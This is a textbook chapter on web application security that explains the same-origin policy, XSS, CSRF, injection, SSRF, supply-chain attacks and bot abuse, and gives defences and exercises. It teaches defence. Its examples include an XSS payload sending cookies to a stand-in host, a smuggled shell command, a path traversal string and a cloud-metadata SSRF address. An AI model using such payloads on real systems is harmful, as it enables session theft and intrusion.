# Web security

A web application is open to the whole world, day and night. The good news: the attacks are few and well known, and for each there is a clean solution. If you know the ones in this chapter, you know what goes wrong most of the time.

## The same-origin policy

Your browser runs programs of strangers all the time. What stops `evil.example` from reading your mail in the next tab? The **same-origin policy**: a script may only read data from its own **origin**, meaning scheme + host + port.

It may *send* requests to other origins, and embed images, scripts and frames from there. It just may not *read* the answers. Remember this asymmetry, for it explains the rest.

**CORS** (cross-origin resource sharing) *relaxes* the rule. With `Access-Control-Allow-Origin`, the server says who else may read. For risky requests, the browser asks first (**preflight**, an `OPTIONS` request). So a CORS error is not the browser's fault. The server has not allowed it. And CORS protects only against browsers; `curl` does not care.

## XSS: foreign script in your page

**Cross-site scripting**: input lands in the page as HTML.

```python
import html

comment = "<script>fetch('//evil.example/?c=' + document.cookie)</script>"
print("wrong:", f"<p>{comment}</p>")
print("right:", f"<p>{html.escape(comment)}</p>")
```

```output
wrong: <p><script>fetch('//evil.example/?c=' + document.cookie)</script></p>
right: <p>&lt;script&gt;fetch(&#x27;//evil.example/?c=&#x27; + document.cookie)&lt;/script&gt;</p>
```

The script then runs as *your* page, with all the rights of the person looking at it.

- **Stored**: it is in the database and hits every visitor.
- **Reflected**: it is in a link, and the page repeats it.
- **DOM-based**: your own JavaScript does it, with `innerHTML = location.hash`.

Defences:

1. **Escape at output**, in the way that suits the place. React, Svelte, Vue and good templates do it by themselves. Every way around it (`dangerouslySetInnerHTML`, `{@html}`, `v-html`) deserves suspicion.
2. If users may write HTML: a tested sanitiser (DOMPurify), never your own regex.
3. **Content Security Policy** (CSP) as a second layer: a header that says which scripts may run at all, best with a random **nonce** for each page.
4. `HttpOnly` cookies limit the damage.
5. Check links: `javascript:...` is a valid `href`.

## CSRF: your browser as a tool

This is called **cross-site request forgery**. You are logged in at your bank. On `evil.example` there is a hidden form that submits to `bank.example/transfer`. The browser sends your cookies along.

Defences: `SameSite=Lax` or `Strict` on cookies (now often the default), a **CSRF token** that a foreign page cannot read, checking `Origin` or `Sec-Fetch-Site`, and never changing anything by GET.

## Injection

**SQL injection** you saw in the first chapter: parameters, always. The names of columns and tables cannot be parameters. For those, use a fixed list of permitted ones.

**Command injection** looks like this:

```python
import subprocess
name = "photo.png; echo I could have deleted everything"
print(subprocess.run(f"echo converting {name}", shell=True, capture_output=True, text=True).stdout)
print(subprocess.run(["echo", "converting", name], capture_output=True, text=True).stdout)
```

```output
converting photo.png
I could have deleted everything

converting photo.png; echo I could have deleted everything
```

Pass a list, not a string through the shell. Better still, use a library.

**Path traversal** looks like this: `?file=../../etc/passwd`. Resolve the path completely, then check that it still lies in the permitted folder.

**Template injection**, **XXE** (XML that loads external files; switch it off in the parser), **unsafe deserialisation** (Python's `pickle` and Java's native format can run code when *loading*; use JSON for foreign data).

## SSRF: your server as a tool

Your service fetches a preview of a URL that a user enters. The user enters `http://169.254.169.254/...`, the metadata address in many clouds, and gets keys to your cloud account. In 2019, Capital One lost the data of 100 million people in this way.

Checking the name is not enough: it can point to an inner address, change between check and use (**DNS rebinding**), or redirect. Better: resolve the name yourself, check the address, connect to exactly *this* address, check each redirect, and let such fetches run in a network that cannot reach anything internal.

## Authorisation

At the top of the OWASP list for years: **broken access control**. See the previous chapter. Also **mass assignment**: the client sends `{"name": "Ada", "role": "admin"}` and the server saves all fields. List the permitted ones explicitly.

## Supply chain

An average JavaScript project has over a thousand dependencies. Each can execute code on your computer during installation.

- **Typosquatting**: a package is called `reqeusts` instead of `requests`.
- **Taken-over packages**: an author's account gets stolen, or a tired maintainer hands over to a friendly stranger. In 2024, an attacker worked on `xz` helpfully for two years before building in a back door. It was found because logging in over SSH took half a second longer than it should.

Defences: few dependencies, lock files with checksums, updates with a few days' delay for new versions, automatic warnings about known holes, no secrets in the build environment that are not needed there.

**Secrets** do not belong in Git. If it has happened: change the key *at once*. Deleting the commit is not enough, because bots find it within minutes.

## Other things worth knowing

- **Clickjacking**: an attacker's page puts yours invisibly over its own, so that people click on it without knowing. `frame-ancestors 'none'` in the CSP prevents it.
- **Open redirect**: `?next=https://evil.example`. Permit only your own paths.
- **Uploads**: serve them from a *different domain*, with a type you determine yourself. An SVG can contain script.
- **Rate limits** for login, password reset, and anything expensive.
- **Race conditions**: redeem a voucher twenty times in the same millisecond. Transactions and unique constraints in the database.
- **Error messages**: details in the log, not on the page.

## Bots and abuse

Not every attack breaks something. Many use your site exactly as built, only a million times: trying stolen passwords (**credential stuffing**), false accounts, bought-up tickets, spam, copied content, tried-out card numbers.

You can't keep bots out completely. You make it *more expensive* than it's worth:

1. **Limits at several levels**: per address, account, device, card, and for the whole system. Only per IP is useless: attackers rent millions of home connections (**residential proxies**), while a whole university may sit behind one address.
2. **Cost where the value is**: confirm the phone number not at registration but before the first payout.
3. **Signals**: age of the account, speed of typing, impossible travel, a TLS fingerprint that doesn't match the claimed browser. One proves nothing, and together they give a score.
4. **CAPTCHA**: programs and paid people solve them for a fraction of a cent, and people with disabilities fail. Use them only on suspicion, never for everybody.
5. **React quietly**: slow down, hold for review. A clear "blocked" tells the attacker what to change.

Good bots (search engines) identify themselves; verify by DNS rather than by name. `robots.txt` is a request, not a lock. And measure those wrongly blocked too: they're customers, and they usually don't complain, they leave.

## Headers for a start

```text
Strict-Transport-Security: max-age=31536000; includeSubDomains
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'; base-uri 'none'
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
```

## Jargon you can now read

| Term | Meaning |
|---|---|
| Origin | Scheme, host and port |
| SOP, CORS, preflight | Reading only one's own; exceptions; asking first |
| XSS | Foreign script in your page |
| CSRF / SSRF | The browser / the server makes a request for the attacker |
| CSP | List of what a page may load and run |
| Sanitise / escape | Remove dangerous parts / make them harmless as text |
| OWASP Top 10 | List of the most important classes |
| SBOM, SCA | List of components; checking them for known holes |
| WAF | Filter in front of it, a second layer |
| Credential stuffing | Trying stolen passwords elsewhere |
| Residential proxy | Traffic through ordinary homes |
| Scraping | Collecting content automatically |

## Exercises

1. An API for your own front end on another subdomain fails with a CORS error. A colleague suggests `Access-Control-Allow-Origin: *`. When is that fine, and when not?
2. Name everything wrong with `db.execute("DELETE FROM posts WHERE id=" + request.GET["id"])`.
3. Why does escaping belong at the *output* and not at the input?

<details><summary>Answers</summary>

1. For public data without login, it is fine. (With cookies, browsers refuse `*` anyway.) Otherwise name the permitted origin exactly.
2. SQL injection; deletes by GET; no CSRF protection; no check whether the post belongs to the user.
3. Only at the output do you know the context: HTML text, attribute, URL, JavaScript, SQL and CSV each need something different. And the stored data stays clean (no `O&#39;Brien` in letters).

</details>

## Going deeper

- PortSwigger Web Security Academy: free, with exercises for each kind. The best place to practise.
- OWASP Cheat Sheet Series.
- *The Tangled Web*, Michał Zalewski, for the odd corners of browsers.
